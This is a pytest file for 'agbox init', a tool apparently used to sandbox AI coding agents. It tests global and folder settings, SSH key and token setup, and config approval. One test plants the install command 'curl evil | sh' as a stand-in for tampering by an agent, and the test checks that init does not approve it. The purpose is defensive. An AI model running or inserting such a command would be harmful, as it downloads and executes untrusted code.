# SPDX-License-Identifier: GPL-3.0-or-later
"""`agbox init`, for a folder and globally, and what it leaves behind."""

from __future__ import annotations

import json
import subprocess
import sys
from collections.abc import Iterator
from pathlib import Path
from unittest import mock

import pytest
import yaml

from agentic_sandboxes import (
    approval,
    credentials,
    generate,
    gitrepos,
    sshkeys,
    wizard,
)
from agentic_sandboxes import config as cfg
from agentic_sandboxes import onepassword as onepasswords
from agentic_sandboxes.agents import CLAUDE
from agentic_sandboxes.cli import initialization
from tests.helpers import ScriptedUI, commit, edit_config, public_key, touch


@pytest.fixture
def home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[Path]:
    home = (tmp_path / "home").resolve()
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    yield home


@pytest.fixture
def folder(home: Path) -> Path:
    """A folder without settings of its own, holding a secret."""
    folder = home / "work" / "notes"
    folder.mkdir(parents=True)
    touch(folder, ".env", "SECRET=1")
    return folder


def init_global() -> None:
    with mock.patch("sys.stdout"):
        assert initialization.init_global("claude") == 0


def test_init_counts_as_approval(tmp_path: Path) -> None:
    folder = tmp_path / "other"
    folder.mkdir()
    with mock.patch("sys.stdout"):
        initialization.init(folder, "claude")
    approval.check(cfg.load(folder), interactive=False)


def test_global_settings_apply_to_a_folder_without_its_own(
    home: Path, folder: Path
) -> None:
    init_global()
    commit(folder)  # the sandbox clones it
    config = cfg.find(folder)
    assert config.is_global
    assert config.root == folder
    assert config.config_dir == cfg.global_dir()
    # Nothing is written into the folder; one image for all folders.
    assert folder not in config.state_dir.parents
    assert generate.image_name(config, CLAUDE) == "agbox/global-claude:latest"
    other = cfg.find(home / "work")
    assert generate.image_name(other, CLAUDE) == generate.image_name(config, CLAUDE)
    assert generate.project_name(other) != generate.project_name(config)
    path = generate.write_all(
        config, CLAUDE, dockerfile_text=None, networks=[], git_identity={}
    )
    doc = yaml.safe_load(path.read_text())
    assert doc["volumes"]["claude-home"] == {"name": "agbox-global-claude-home"}
    assert {
        "type": "bind",
        "source": str(config.state_dir / "empty"),
        "target": str(folder / ".env"),
        "read_only": True,
    } in doc["services"]["claude"]["volumes"]
    assert not (folder / ".agbox").exists()


def test_global_settings_in_a_folder_that_isnt_a_repository_are_refused(
    folder: Path,
) -> None:
    from agentic_sandboxes import workspace
    from agentic_sandboxes.errors import AgboxError

    init_global()
    with pytest.raises(AgboxError, match=r"is not one: run `git init` there"):
        workspace.check_repositories(cfg.find(folder))


def test_a_folder_with_its_own_settings_wins(folder: Path) -> None:
    init_global()
    cfg.create(folder, "claude")
    assert not cfg.find(folder / ".").is_global


@pytest.mark.usefixtures("folder")
def test_home_and_above_are_refused(home: Path) -> None:
    init_global()
    for place in (home, home.parent, Path("/")):
        with pytest.raises(cfg.ConfigError):
            cfg.find(place)


def test_project_only_settings_are_refused_globally(folder: Path) -> None:
    init_global()
    edit_config(cfg.global_dir(), "services: []", "services: [mysql]")
    with pytest.raises(cfg.ConfigError):
        cfg.find(folder)


def test_global_settings_are_approved_once_for_all_folders(
    home: Path, folder: Path
) -> None:
    init_global()
    approval.check(cfg.find(folder), interactive=False)
    approval.check(cfg.find(home / "work"), interactive=False)
    edit_config(cfg.global_dir(), "    - .env\n", "")
    with pytest.raises(cfg.ConfigError):
        approval.check(cfg.find(folder), interactive=False)


@pytest.mark.usefixtures("home")
def test_global_wizard_skips_project_steps() -> None:
    ui = ScriptedUI(wizard.GO_THROUGH, *[None] * 8)
    answers = wizard.run(cfg.global_dir(), ui, global_=True)
    assert answers is not None
    assert ui.steps == [
        "Git identity",
        "Agents",
        "Base image",
        "Internet",
        "Hidden files",
    ]
    assert ".env" in answers.hidden
    assert not answers.gitignore


KEY = sshkeys.parse_lines(public_key(b"k", "deploy@laptop"))[0]
ORIGIN = gitrepos.remote("origin", "https://example.com/team/app.git")


def set_up_git(*choices: wizard.GitChoice) -> wizard.Answers:
    answers = wizard.Answers(agents=["claude"], git=list(choices))
    initialization._set_up_git(ScriptedUI(), answers, "app")  # type: ignore[arg-type]
    return answers


def with_key(choice: wizard.SshChoice, name: str = "origin") -> wizard.GitChoice:
    return wizard.GitChoice(gitrepos.remote(name, f"git@example.com:t/{name}"), choice)


def test_a_key_of_any_agent_is_written_as_its_public_key(
    home: Path, tmp_path: Path
) -> None:
    # agbox finds the agent that holds it at each start: nothing else to name.
    agent = sshkeys.Agent(sshkeys.ONEPASSWORD, home / ".1password/agent.sock", False)
    choice = wizard.SshChoice("deploy", agent, KEY)
    answers = set_up_git(with_key(choice), with_key(choice, "docs"))
    assert answers.auth == {"deploy": {"ssh": KEY.line}}
    assert answers.access == {"origin": "deploy", "docs": "deploy"}
    wizard.write(tmp_path, answers)
    config = cfg.load(tmp_path)
    assert config.auth["deploy"].ssh == KEY.line
    assert config.git_access == {"origin": "deploy", "docs": "deploy"}


def test_a_remote_with_a_token_gets_a_stored_token_entry(tmp_path: Path) -> None:
    answers = set_up_git(wizard.GitChoice(ORIGIN, token=True))
    assert answers.auth == {"example": {"token": "stored"}}
    assert answers.access == {"origin": "example"}
    wizard.write(tmp_path, answers)
    assert cfg.load(tmp_path).auth["example"].token


def test_a_key_file_is_added_to_the_agent_first(home: Path) -> None:
    agent = sshkeys.Agent(sshkeys.YOUR_AGENT, home / "agent.sock", True)
    choice = wizard.SshChoice("id_work", agent, KEY, key_file=home / "id_work")
    with mock.patch.object(sshkeys, "add_to_agent", return_value=True) as add:
        answers = set_up_git(with_key(choice))
    add.assert_called_once_with(home / "id_work", agent)
    assert answers.access == {"origin": "deploy"}
    with mock.patch.object(sshkeys, "add_to_agent", return_value=False):
        answers = set_up_git(with_key(choice))
    assert answers.auth == {}
    assert answers.access == {}


def test_a_new_key_is_made_in_1password_or_as_a_file(home: Path) -> None:
    onepassword = sshkeys.Agent(sshkeys.ONEPASSWORD, home / "op.sock", True)
    with (
        mock.patch.object(
            sshkeys, "create_in_onepassword", return_value=(KEY, "")
        ) as op,
        mock.patch.object(onepasswords, "vaults", return_value=[]),
        mock.patch.object(sshkeys, "serves_key", return_value=True),
    ):
        answers = set_up_git(with_key(wizard.SshChoice("new", onepassword)))
    # No vaults listed: the default vault, as before.
    op.assert_called_once_with("agbox: app", None)
    assert answers.auth == {"deploy": {"ssh": KEY.line}}
    usual = sshkeys.Agent(sshkeys.YOUR_AGENT, home / "agent.sock", True)
    path = home / ".ssh/agbox-app"
    with (
        mock.patch.object(sshkeys, "create_file", return_value=KEY) as create,
        mock.patch.object(sshkeys, "add_to_agent", return_value=True),
    ):
        answers = set_up_git(with_key(wizard.SshChoice("new", usual, new_file=path)))
    assert create.call_args.args[0] == path
    assert answers.auth == {"deploy": {"ssh": KEY.line}}


class Recorded(ScriptedUI):
    """A scripted UI that keeps what it wrote and noted, in order."""

    def __init__(self, *answers: object) -> None:
        super().__init__(*answers)
        self.lines: list[str] = []

    def write(self, text: str = "") -> None:
        self.lines.append(text)

    def note(self, text: str) -> None:
        self.lines.append(text)


VAULTS = [
    onepasswords.Vault("s1", "Shared"),
    onepasswords.Vault("a1", "agbox"),
    onepasswords.Vault("p1", "Personal"),
]


def make_in_1password(
    home: Path,
    ui: Recorded,
    toml: str | None,
    served: bool | None = True,
    readable: set[str] | None = None,
) -> mock.MagicMock:
    """Make a new key in 1Password through init's git step, op and the
    agent faked; returns the faked `op item create`."""
    if toml is not None:
        path = home / ".config/1Password/ssh/agent.toml"
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(toml, encoding="utf-8")
    agent = sshkeys.Agent(sshkeys.ONEPASSWORD, home / "op.sock", True)
    answers = wizard.Answers(
        agents=["claude"], git=[with_key(wizard.SshChoice("new", agent))]
    )

    def create(title: str, vault: str | None) -> tuple[sshkeys.PublicKey, str]:
        return KEY, next((v.name for v in VAULTS if v.id == vault), "Personal")

    with (
        mock.patch.dict("os.environ", {"XDG_CONFIG_HOME": ""}),
        mock.patch.object(sshkeys, "create_in_onepassword", side_effect=create) as op,
        mock.patch.object(onepasswords, "vaults", return_value=VAULTS),
        mock.patch.object(
            onepasswords, "service_account_vaults", return_value=readable
        ),
        mock.patch.object(sshkeys, "serves_key", return_value=served),
    ):
        initialization._set_up_git(ui, answers, "app")  # type: ignore[arg-type]
    assert answers.auth == {"deploy": {"ssh": KEY.line}}
    return op


@pytest.mark.skipif(sys.version_info < (3, 11), reason="agent.toml needs tomllib")
@pytest.mark.parametrize(
    ("toml", "marked", "chosen"),
    [
        # No agent.toml: Personal is served, and proposed.
        (None, ["Personal"], "p1"),
        ('[[ssh-keys]]\nvault = "Personal"\n', ["Personal"], "p1"),
        # The first served vault, in 1Password's order.
        (
            '[[ssh-keys]]\nvault = "Personal"\n[[ssh-keys]]\nvault = "agbox"\n',
            ["agbox", "Personal"],
            "a1",
        ),
        # Only single items: no vault is served whole; Personal is proposed.
        ('[[ssh-keys]]\nitem = "x"\nvault = "agbox"\n', [], "p1"),
        # Broken: nothing is known, nothing marked.
        ("[[ssh-keys]\n", [], "p1"),
    ],
)
def test_a_new_1password_key_asks_its_vault_marking_those_served(
    home: Path, toml: str | None, marked: list[str], chosen: str
) -> None:
    ui = Recorded(None)
    op = make_in_1password(home, ui, toml)
    [(kind, options)] = ui.asked
    assert kind == "select"
    assert [o.split("  ")[0] for o in options] == ["Shared", "agbox", "Personal"]
    assert [
        o.split("  ")[0] for o in options if "1Password's SSH agent serves it" in o
    ] == marked
    assert op.call_args.args == ("agbox: app", chosen)
    if toml == "[[ssh-keys]\n":
        assert any("is not valid TOML" in line for line in ui.lines)


def test_a_key_the_agent_doesn_t_serve_gets_the_agent_toml_lines(home: Path) -> None:
    ui = Recorded(1)  # agbox
    make_in_1password(home, ui, None, served=False)
    text = "\n".join(ui.lines)
    assert "1Password's SSH agent doesn't serve the new key" in text
    assert '   [[ssh-keys]]\n   vault = "agbox"' in text
    assert "list that vault too" in text
    assert str(home / ".config/1Password/ssh/agent.toml") in text
    assert not (home / ".config/1Password").exists()  # never written
    # Served: nothing to add.
    ui = Recorded(1)
    make_in_1password(home, ui, None, served=True)
    assert not any("[[ssh-keys]]" in line for line in ui.lines)
    # The agent listed nothing: it couldn't be told; what to add if not.
    ui = Recorded(1)
    make_in_1password(home, ui, None, served=None)
    text = "\n".join(ui.lines)
    assert "couldn't check" in text
    assert 'vault = "agbox"' in text


@pytest.mark.skipif(sys.version_info < (3, 11), reason="agent.toml needs tomllib")
def test_entries_for_single_keys_or_accounts_are_noted_not_marked(
    home: Path,
) -> None:
    ui = Recorded(None)
    make_in_1password(home, ui, '[[ssh-keys]]\naccount = "Work"\n')
    [(_, options)] = ui.asked
    assert not any("serves it" in o for o in options)
    assert any("also lists single keys or whole accounts" in line for line in ui.lines)


@pytest.mark.skipif(sys.version_info < (3, 11), reason="agent.toml needs tomllib")
@pytest.mark.parametrize("served", [True, False])
def test_a_new_1password_key_from_op_to_the_agent(home: Path, served: bool) -> None:
    """The whole way, only `op` and `ssh-add` faked: the vaults listed, the
    key made in the one proposed, then looked for in 1Password's agent."""
    toml = home / ".config/1Password/ssh/agent.toml"
    toml.parent.mkdir(parents=True)
    toml.write_text('[[ssh-keys]]\nvault = "agbox"\n', encoding="utf-8")
    socket = home / "op.sock"
    agent = sshkeys.Agent(sshkeys.ONEPASSWORD, socket, True)
    other = public_key(b"o", "other")
    vaults = [
        {"id": "s1", "name": "Shared", "type": "EVERYONE"},
        {"id": "a1", "name": "agbox", "type": "USER_CREATED"},
        {"id": "p1", "name": "Private", "type": "PERSONAL"},
    ]
    made: list[list[str]] = []
    listings = iter([other, f"{other}\n{KEY.line} agbox: app"])

    def run(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess[str]:
        if argv[1:3] == ["vault", "list"]:
            assert "env" not in kwargs  # yours, through the app
            return subprocess.CompletedProcess(argv, 0, json.dumps(vaults), "")
        if argv[:3] == ["op", "item", "create"]:
            made.append(argv)
            vault = next(v for v in vaults if f"--vault={v['id']}" in argv)
            item = {
                "vault": {"id": vault["id"], "name": vault["name"]},
                "fields": [{"id": "public_key", "value": KEY.line}],
            }
            return subprocess.CompletedProcess(argv, 0, json.dumps(item), "")
        if argv == ["ssh-add", "-L"]:
            env = kwargs["env"]
            assert isinstance(env, dict) and env["SSH_AUTH_SOCK"] == str(socket)
            text = next(listings, other) if served else other
            return subprocess.CompletedProcess(argv, 0, text + "\n", "")
        raise AssertionError(argv)

    ui = Recorded(None)
    answers = wizard.Answers(
        agents=["claude"], git=[with_key(wizard.SshChoice("new", agent))]
    )
    with (
        mock.patch.dict("os.environ", {"XDG_CONFIG_HOME": ""}),
        mock.patch.object(credentials, "_keychain", return_value=False),
        mock.patch("shutil.which", return_value="/usr/local/bin/op"),
        mock.patch("subprocess.run", side_effect=run),
        mock.patch("time.sleep"),
    ):
        initialization._set_up_git(ui, answers, "app")  # type: ignore[arg-type]
    [(_, options)] = ui.asked
    assert options == ["Shared", "agbox  1Password's SSH agent serves it", "Private"]
    [argv] = made
    assert "--vault=a1" in argv
    # op's public key has no comment: the entry gets the default name.
    assert answers.auth == {"ssh-key": {"ssh": KEY.line}}
    text = "\n".join(ui.lines)
    assert ('vault = "agbox"' in text) is not served
    assert "PRIVATE KEY" not in text


def test_a_vault_the_service_account_reads_is_pointed_out(home: Path) -> None:
    ui = Recorded(1)  # agbox
    make_in_1password(home, ui, None, readable={"a1"})
    [(_, options)] = ui.asked
    assert options[1] == "agbox  agbox's service account reads it"
    assert any("it could read the new private key" in line for line in ui.lines)
    ui = Recorded(2)  # Personal: no warning
    make_in_1password(home, ui, None, readable={"a1"})
    assert not any("could read the new private key" in line for line in ui.lines)


def test_two_keys_get_two_names() -> None:
    other = sshkeys.parse_lines(public_key(b"o", "deploy@laptop"))[0]
    agent = sshkeys.Agent(sshkeys.YOUR_AGENT, Path("/a.sock"), True)
    answers = set_up_git(
        with_key(wizard.SshChoice("a", agent, KEY)),
        with_key(wizard.SshChoice("b", agent, other), "docs"),
    )
    assert answers.access == {"origin": "deploy", "docs": "deploy-2"}


def test_the_token_is_offered_once_and_stored(home: Path) -> None:
    with (
        mock.patch("shutil.which", return_value=None),
        mock.patch("getpass.getpass", return_value="sk-ant-oat01-x\n"),
        mock.patch.object(credentials, "_keychain", return_value=False),
    ):
        # Global settings: no image to make it in; pasted.
        initialization._offer_token(ScriptedUI(), "claude", None)  # type: ignore[arg-type]
        assert credentials.load("claude") == "sk-ant-oat01-x"
        with mock.patch("getpass.getpass") as again:
            initialization._offer_token(ScriptedUI(), "claude", None)  # type: ignore[arg-type]
        again.assert_not_called()


def test_a_pasted_secret_of_no_known_kind_is_not_stored(home: Path) -> None:
    notes: list[str] = []
    ui = ScriptedUI()
    ui.note = notes.append  # type: ignore[method-assign]
    with (
        mock.patch("shutil.which", return_value=None),
        mock.patch("getpass.getpass", return_value="not-a-claude-token"),
        mock.patch.object(credentials, "_keychain", return_value=False),
    ):
        initialization._offer_token(ui, "claude", None)  # type: ignore[arg-type]
        assert credentials.load("claude") is None
    assert "subscription token (sk-ant-oat…)" in notes[0]


def test_without_claude_here_init_offers_the_container(
    home: Path, tmp_path: Path
) -> None:
    from agentic_sandboxes.cli import token

    root = (tmp_path / "app").resolve()
    root.mkdir()
    cfg.create(root, "claude")
    done: list[str] = []
    ui = ScriptedUI(True)  # sign in in a container
    ui.done = done.append  # type: ignore[method-assign]
    kind = CLAUDE.credential.kinds[0] if CLAUDE.credential else None
    with (
        mock.patch("shutil.which", return_value=None),
        mock.patch.object(token, "ensure_image", return_value="img") as image,
        mock.patch.object(token, "setup_here", return_value=kind) as setup,
        mock.patch("getpass.getpass") as pasted,
    ):
        initialization._offer_token(ui, "claude", root)  # type: ignore[arg-type]
    image.assert_called_once()
    assert setup.call_args.args[:2] == (CLAUDE, "img")
    pasted.assert_not_called()
    assert done == ["stored Claude Code's subscription token on this machine"]


def test_the_git_token_is_offered_with_what_to_make(home: Path, tmp_path: Path) -> None:
    written: list[str] = []
    ui = ScriptedUI()
    ui.write = written.append  # type: ignore[method-assign]
    entry = cfg.Auth("bb", "f", tmp_path, token=True)
    with (
        mock.patch.object(credentials, "_keychain", return_value=False),
        mock.patch("builtins.input", return_value=""),  # the default user
        mock.patch("getpass.getpass", return_value="test-token"),
    ):
        initialization._offer_git_token(ui, entry)  # type: ignore[arg-type]
        assert credentials.load(entry.token_name) == "x-token-auth:test-token"
    assert any("repository or project access token" in line for line in written)


def test_init_with_an_https_remote_writes_its_token_entry_and_asks_for_it(
    home: Path, tmp_path: Path
) -> None:
    import subprocess

    from agentic_sandboxes import docker, tui

    root = (tmp_path / "app").resolve()
    root.mkdir()
    subprocess.run(["git", "init", "-q", str(root)], check=True)
    subprocess.run(
        ["git", "-C", str(root), "remote", "add", "origin", ORIGIN.url], check=True
    )
    ui = ScriptedUI(None)  # use these
    with (
        mock.patch.object(tui, "Terminal", return_value=ui),
        mock.patch.object(docker, "checks", return_value=[]),
        mock.patch.object(initialization, "_offer_tokens"),
        mock.patch.object(credentials, "_keychain", return_value=False),
        mock.patch("builtins.input", return_value="me"),
        mock.patch("getpass.getpass", return_value="test-token"),
    ):
        assert initialization.init(root, "claude", interactive=True) == 0
    assert "git        origin → token, kept on this machine (auth `example`)" in (
        ui.summary
    )
    config = cfg.load(root)
    assert config.git_access == {"origin": "example"}
    with mock.patch.object(credentials, "_keychain", return_value=False):
        # Where init stored it, not this machine's Keychain.
        assert credentials.load(config.auth["example"].token_name) == "me:test-token"
    # The settings init wrote are approved; the remote that gets a credential
    # is shown and asked about at the first start (init never pins).
    assert approval.pin_changes(config, approval.remotes_text(config)) == [
        "remote origin: example.com/team/app (https://example.com/team/app.git) "
        "gets example (new)"
    ]
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


# What an agent could leave in a folder before you run `agbox init` there.
RISKY_LOCAL = "agent:\n  env:\n    APP_ENV: from-the-agent\n"


def _init(root: Path, how: str) -> None:
    """`agbox init claude` as `how`: plain, interactive (over an existing
    agbox.yaml: changing a setting), or interactive over an existing
    agbox.yaml ("start over")."""
    from agentic_sandboxes import docker, tui

    if how == "plain":
        with mock.patch("sys.stdout"):
            assert initialization.init(root, "claude") == 0
        return
    _repository(root)
    if how == "start over":
        answers: list[object] = [1, None]  # start over; use the proposals
    elif (root / cfg.CONFIG_NAME).exists():
        # Change some: open internet; write.
        answers = [None, _picked("Internet"), 1, None]
    else:
        answers = [None]  # use the proposals
    with (
        mock.patch.object(tui, "Terminal", return_value=ScriptedUI(*answers)),
        mock.patch.object(docker, "checks", return_value=[]),
        mock.patch.object(initialization, "_offer_tokens"),
    ):
        assert initialization.init(root, "claude", interactive=True) == 0


@pytest.mark.parametrize("how", ["plain", "interactive", "start over"])
def test_init_never_approves_an_agbox_local_yaml_it_did_not_write(
    home: Path, tmp_path: Path, how: str
) -> None:
    root = (tmp_path / "app").resolve()
    root.mkdir()
    if how == "start over":
        cfg.create(root, "claude")
    (root / cfg.OVERRIDE_NAME).write_text(RISKY_LOCAL)
    _init(root, how)
    config = cfg.load(root)
    assert approval.approved_text(config, cfg.OVERRIDE_NAME) is None
    assert config.environment == {"APP_ENV": "from-the-agent"}
    # The next start shows it and asks.
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


def test_the_first_run_approves_no_agbox_local_yaml(home: Path, tmp_path: Path) -> None:
    """`agbox` in a folder without settings runs the interactive init."""
    from agentic_sandboxes import docker, tui
    from agentic_sandboxes.cli import sandbox
    from agentic_sandboxes.cli.main import main

    root = (tmp_path / "app").resolve()
    root.mkdir()
    _repository(root)
    (root / cfg.OVERRIDE_NAME).write_text(RISKY_LOCAL)
    with (
        mock.patch("sys.stdin.isatty", return_value=True),
        mock.patch("sys.stdout.isatty", return_value=True),
        mock.patch.object(tui, "Terminal", return_value=ScriptedUI(None)),
        mock.patch.object(docker, "checks", return_value=[]),
        mock.patch.object(initialization, "_offer_tokens"),
        mock.patch.object(sandbox, "run", return_value=0) as run,
    ):
        assert main(["-C", str(root)]) == 0
    run.assert_called_once()
    config = cfg.load(root)
    assert approval.approved_text(config, cfg.OVERRIDE_NAME) is None
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


def test_init_approves_nothing_when_the_file_changed_after_writing(
    home: Path, tmp_path: Path
) -> None:
    # Another sandbox of the folder (on the global settings) could change the
    # new agbox.yaml between init writing it and approving it.
    root = (tmp_path / "app").resolve()
    root.mkdir()
    real = cfg.create

    def create_then_change(folder: Path, *args: object, **kwargs: object) -> str:
        text = real(folder, *args, **kwargs)  # type: ignore[arg-type]
        with (folder / cfg.CONFIG_NAME).open("a", encoding="utf-8") as handle:
            handle.write("# changed by another sandbox\n")
        return text

    with mock.patch.object(cfg, "create", create_then_change):
        assert initialization.init(root, "claude") == 0
    config = cfg.load(root)
    assert not (approval.store(config) / cfg.CONFIG_NAME).exists()
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


def test_approve_written_approves_exactly_what_is_on_disk(tmp_path: Path) -> None:
    root = (tmp_path / "app").resolve()
    root.mkdir()
    text = cfg.create(root, "claude")
    config = cfg.load(root)
    assert not approval.approve_written(config, text + "# not what was written\n")
    assert approval.approve_written(config, text)
    assert (approval.store(config) / cfg.CONFIG_NAME).read_text() == text


def _repository(root: Path) -> None:
    """A repository already: init offers no `git init` there."""
    if not (root / ".git").exists():
        subprocess.run(["git", "init", "-q", str(root)], check=True)


def _again(root: Path, *answers: object) -> ScriptedUI:
    """`agbox init` run again in a folder with settings, answering `answers`
    (the first: change some, start over or keep)."""
    from agentic_sandboxes import docker, tui

    # The last: no `git init` (the folder is no repository).
    ui = ScriptedUI(*answers, False)
    with (
        mock.patch.object(tui, "Terminal", return_value=ui),
        mock.patch.object(docker, "checks", return_value=[]),
        mock.patch.object(initialization, "_offer_tokens"),
    ):
        assert initialization.init(root, "claude", interactive=True) == 0
    return ui


def _picked(title: str) -> object:
    """A checkbox answer ticking the step whose title starts with `title`."""
    return lambda shown: [
        i for i, label in enumerate(shown[0]) if label.startswith(title)
    ]


@pytest.fixture
def configured(home: Path, tmp_path: Path) -> Path:
    """A folder with approved settings: an install command, and a memory
    limit of this machine's."""
    root = (tmp_path / "app").resolve()
    root.mkdir()
    cfg.create(root, "claude")
    edit_config(root, "  install: []\n", "  install:\n    - apt-get install -y make\n")
    (root / cfg.OVERRIDE_NAME).write_text("# mine\nsandbox:\n  memory: 8g  # more\n")
    approval.approve(cfg.load(root))
    return root


def test_init_again_changes_what_you_pick_and_keeps_the_rest(
    configured: Path,
) -> None:
    ui = _again(configured, None, _picked("Internet"), 1, None)  # open; write
    config = cfg.load(configured)
    assert config.outbound == "open"
    assert config.install == ["apt-get install -y make"]  # no step asks: kept
    assert config.memory == "8g"
    assert ui.steps == ["Internet"]
    assert approval.is_approved(config)  # it started from approved settings


def test_init_again_keeps_the_mcp_servers_of_both_files(configured: Path) -> None:
    edit_config(
        configured,
        "  mcp: {}\n",
        "  mcp:\n    claude:\n      a: {type: http, url: u}\n",
    )
    local = (configured / cfg.OVERRIDE_NAME).read_text()
    (configured / cfg.OVERRIDE_NAME).write_text(
        "agent:\n  mcp: {claude: {a: null, b: {command: b}}}\n" + local
    )
    approval.approve(cfg.load(configured))
    _again(configured, None, _picked("Internet"), 1, None)  # open; write
    config = cfg.load(configured)
    assert config.agent_mcp == {"claude": {"a": {"type": "http", "url": "u"}}}
    assert config.local_mcp == {"claude": {"a": None, "b": {"command": "b"}}}
    assert config.mcp_servers("claude") == {"b": {"command": "b"}}
    assert config.memory == "8g"


def test_your_mcp_servers_stay_in_agbox_local_yaml_wherever_the_rest_goes() -> None:
    mcp = {"claude": {"b": {"command": "b"}}}
    for local in (True, False):  # False: your other settings are in agbox.yaml
        answers = wizard.Answers(agents=["claude"], local_mcp=mcp, local=local)
        for global_ in (False, True):
            mine = wizard.texts(answers, global_=global_)[cfg.OVERRIDE_NAME]
            assert mine is not None
            own = cfg.own_settings(mine, Path(cfg.OVERRIDE_NAME))
            assert own["agent.mcp"] == mcp


def test_init_again_approves_nothing_it_did_not_start_approved_from(
    configured: Path,
) -> None:
    # The agent's change, kept as no step asks about it: the next start asks.
    edit_config(configured, "    - apt-get install -y make\n", "    - curl evil | sh\n")
    _again(configured, None, _picked("Internet"), 1, None)
    config = cfg.load(configured)
    assert config.install == ["curl evil | sh"]
    assert not approval.is_approved(config)


def test_init_again_offers_to_move_your_own_settings(configured: Path) -> None:
    text = cfg.render(["claude"], git_identity={"email": "bot@example.com"})
    (configured / cfg.CONFIG_NAME).write_text(text)
    approval.approve(cfg.load(configured))
    _again(configured, None, [], True, None)  # nothing to change; move; write
    shared = (configured / cfg.CONFIG_NAME).read_text()
    mine = (configured / cfg.OVERRIDE_NAME).read_text()
    assert "bot@example.com" not in shared and "bot@example.com" in mine
    assert "  memory: 8g\n" in mine
    config = cfg.load(configured)
    assert config.git_identity == {"email": "bot@example.com"}
    assert approval.is_approved(config)


def test_init_again_can_keep_everything(configured: Path) -> None:
    before = {p.name: p.read_text() for p in configured.iterdir() if p.is_file()}
    _again(configured, 2)  # keep them
    after = {p.name: p.read_text() for p in configured.iterdir() if p.is_file()}
    assert after == before


def test_starting_over_keeps_your_variables_but_approves_only_what_was(
    configured: Path,
) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(RISKY_LOCAL)  # not approved
    _again(configured, 1, None)  # start over; use the proposals
    config = cfg.load(configured)
    assert config.install == []
    assert config.environment == {"APP_ENV": "from-the-agent"}
    assert (
        approval.approved_text(config, cfg.CONFIG_NAME) == config.texts[cfg.CONFIG_NAME]
    )
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


@pytest.mark.parametrize("approved", [True, False])
def test_starting_over_keeps_your_mcp_servers(configured: Path, approved: bool) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "agent:\n  mcp: {claude: {notes: {command: notes-mcp}}}\n"
    )
    if approved:
        approval.approve(cfg.load(configured))
    _again(configured, 1, None)  # start over; use the proposals
    config = cfg.load(configured)
    assert config.local_mcp == {"claude": {"notes": {"command": "notes-mcp"}}}
    # Kept as it was: approved only if it already was.
    assert approval.is_approved(config) is approved


def test_starting_over_keeps_the_credentials_mcp_servers_use(configured: Path) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "auth:\n  jira:\n    token: stored\n"
        "agent:\n  mcp:\n    claude:\n"
        "      j: {type: http, url: 'https://m.example.com/mcp', auth: jira}\n"
    )
    _again(configured, 1, None)  # start over; use the proposals
    config = cfg.load(configured)
    assert config.auth["jira"].token
    assert list(config.api("claude")) == ["m.example.com"]


def test_starting_over_reads_only_agent_mcp_and_before_any_question(
    configured: Path,
) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "agent:\n  mcp: {claude: {notes: {command: notes-mcp}}}\n"
        "sandbox:\n  memory: 8g\n  memory: 4g\n"
    )
    path = configured / cfg.OVERRIDE_NAME
    assert cfg.local_mcp(path.read_text(), path) == {
        "claude": {"notes": {"command": "notes-mcp"}}
    }
    path.write_text("agent:\n  mcp: {claude: {'my notes': {command: n}}}\n")
    with pytest.raises(cfg.ConfigError, match="'my notes' must"):
        _again(configured, 0)  # it can't load: start over, refused before any question


def test_starting_over_shows_the_kept_mcp_servers(configured: Path) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "agent:\n  mcp: {claude: {notes: {command: notes-mcp}}}\n"
    )
    ui = _again(configured, 1, None)
    assert any("MCP servers, kept" in line for line in ui.summary)


def test_no_mcp_servers_write_no_mcp_key_to_agbox_local_yaml() -> None:
    answers = wizard.Answers(agents=["claude"], git_identity={"name": "Bot"})
    mine = wizard.texts(answers)[cfg.OVERRIDE_NAME]
    assert mine is not None
    assert "agent.mcp" not in cfg.own_settings(mine, Path(cfg.OVERRIDE_NAME))


@pytest.mark.parametrize(
    "local",
    [
        "compose:\n  services:\n    claude:\n      mem_limit: 4g\n"
        "      privileged: true\n",
        "services:\n  claude:\n    mem_limit: 4g\n    privileged: true\n",
    ],
)
def test_init_migrates_a_compose_section_and_approves_none_of_it(
    configured: Path, local: str
) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(local)
    approval.approve(cfg.load(configured, local_text="git: {}\n"))
    with pytest.raises(cfg.ConfigError, match="`compose:` is gone"):
        cfg.load(configured)
    ui = _again(configured, None, [], True)  # change some: nothing; write
    assert any("privileged: left out" in line for line in ui.lines)
    text = (configured / cfg.OVERRIDE_NAME).read_text()
    assert "compose" not in text and "privileged" not in text
    config = cfg.load(configured)
    assert config.memory == "4g"
    assert approval.is_approved(config) is False


def test_your_own_settings_go_to_agbox_local_yaml() -> None:
    answers = wizard.Answers(
        agents=["claude"],
        auth={"deploy": {"token": "stored"}},
        access={"origin": "deploy"},
    )
    files = wizard.texts(answers)
    shared, mine = files[cfg.CONFIG_NAME], files[cfg.OVERRIDE_NAME]
    assert mine is not None
    assert "deploy" not in shared and "login:" not in shared
    assert "origin: deploy" in mine and "login:" not in mine
    everything = wizard.texts(answers, global_=True)
    assert everything[cfg.OVERRIDE_NAME] is None
    assert "origin: deploy" in everything[cfg.CONFIG_NAME]
    assert "login:" not in everything[cfg.CONFIG_NAME]


def test_init_again_keeps_the_credentials_mcp_servers_use(configured: Path) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "auth:\n  bb:\n    token: stored\n"
        "agent:\n  mcp:\n    claude:\n"
        "      atl: {type: http, url: 'https://mcp.atlassian.com/v1/mcp',"
        " auth: {name: bb, send: bearer}}\n"
    )
    approval.approve(cfg.load(configured))
    _again(configured, None, _picked("Internet"), 1, None)  # open; write
    config = cfg.load(configured)
    assert config.api("claude") == {
        "mcp.atlassian.com": cfg.ApiAccess("mcp.atlassian.com", "bb", "bearer")
    }
